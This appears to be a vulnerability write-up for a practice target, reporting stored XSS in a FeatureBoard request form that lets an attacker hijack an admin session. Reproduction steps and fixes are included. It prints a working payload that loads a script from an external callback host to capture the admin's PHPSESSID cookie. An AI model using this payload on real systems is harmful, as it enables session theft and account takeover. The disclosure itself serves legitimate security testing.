## Title
Stored XSS in FeatureBoard Sutmit Request Form Leads to Admin Session Hijacking and Account Takeover

## OWASP - Vulnerability
OWASP Top 10 2025 - A05 Injection

## Description
A Stored Cross-Site Scripting (`XSS`) vulnerability exists in the Submit Request form at `https://featureboard.pwnedbox.site/`. User input submitted to the `Feature Title, Desc and Name` fields is stored and rendered in the admin panel without context-aware output encoding. An unauthenticated attacker can submit an external script payload that fires when an administrator views the enquiry, capturing the admin's `PHPSESSID` and allowing full admin account takeover.

## Vulnerable Endpoint
`https://featureboard.pwnedbox.site/`

## Payload Used
```
  '"><script src=https://xss.report/c/cybrnoob></script>
```

## POC / Steps to Reproduce
1. Interact with the interface at `https://featureboard.pwnedbox.site/` and submit the payloads at the `Submit Request` form as seen below.
    <img width="960" height="540" alt="SCR-20261130-rtst" src="https://github.com/user-attachments/assets/891b568e-7f80-406f-b82f-53d879a4f50d" />

2. Login to the admin panel to view the submitted enquiry and see if the payload is reflected in the source code.
  - Here it can be seen that it reflects in three input boxes.
    <img width="960" height="540" alt="SCR-20261130-rwny" src="https://github.com/user-attachments/assets/3c53e1b9-ce78-4d02-85aa-83227ca22b8c" />
    <img width="960" height="540" alt="SCR-20261130-rwvw" src="https://github.com/user-attachments/assets/8cb1577a-2861-42be-afaa-35c6b535d99b" />

3. The payload includes a callback to the attacker controlled domain wherein the captured session content will be displayed.
    <img width="960" height="540" alt="SCR-20261130-rxai" src="https://github.com/user-attachments/assets/bc6b5a87-2e71-4c08-a528-a79fed55cfbe" />

4. Using the `PHPSESSID` captured at the attacker controlled domain, try to login to the admin panel.
  - Here we open an incognito window and successfully login to the admin account using the captured cookie.
    <img width="960" height="540" alt="SCR-20261130-rxer" src="https://github.com/user-attachments/assets/1751b507-ff32-4cce-be89-81724d0fd817" />
    <img width="960" height="540" alt="SCR-20261130-rxhz" src="https://github.com/user-attachments/assets/db181ef2-c9c6-47b1-bba1-ffb37734e519" />

5. With the captured admin session, the attacker has full administrative access to the application, including viewing, modifying, or exfiltrating all stored content and any other data available to the admin role.

## Impact / Risk
1. An attacker can steal session cookies and impersonate any user who views the stored content.
2. Malicious script can display fake login forms, steal credentials, or perform administrative actions in the CMS origin.
3. The script can redirect users, alter page content, or perform actions on their behalf.

## Recommendation
1. Never trust any user input. Treat all parameters as untrusted.
2. Sanitize the input and remove HTML tags server-side instead of relying on a case-sensitive blocklist.
3. Apply context-aware HTML encoding on output so reflected input is rendered as text and never as executable markup.
4. For inline scripts, use JSON encoding plus HTML-safe escaping of <, >, &, ', and ".
5. Set the PHPSESSID cookie with HttpOnly, Secure, and SameSite=Strict/Lax so it cannot be read via JavaScript.
6. Use a vetted encoding library, add a restrictive Content Security Policy, and set HttpOnly and SameSite on session cookies as defense in depth.
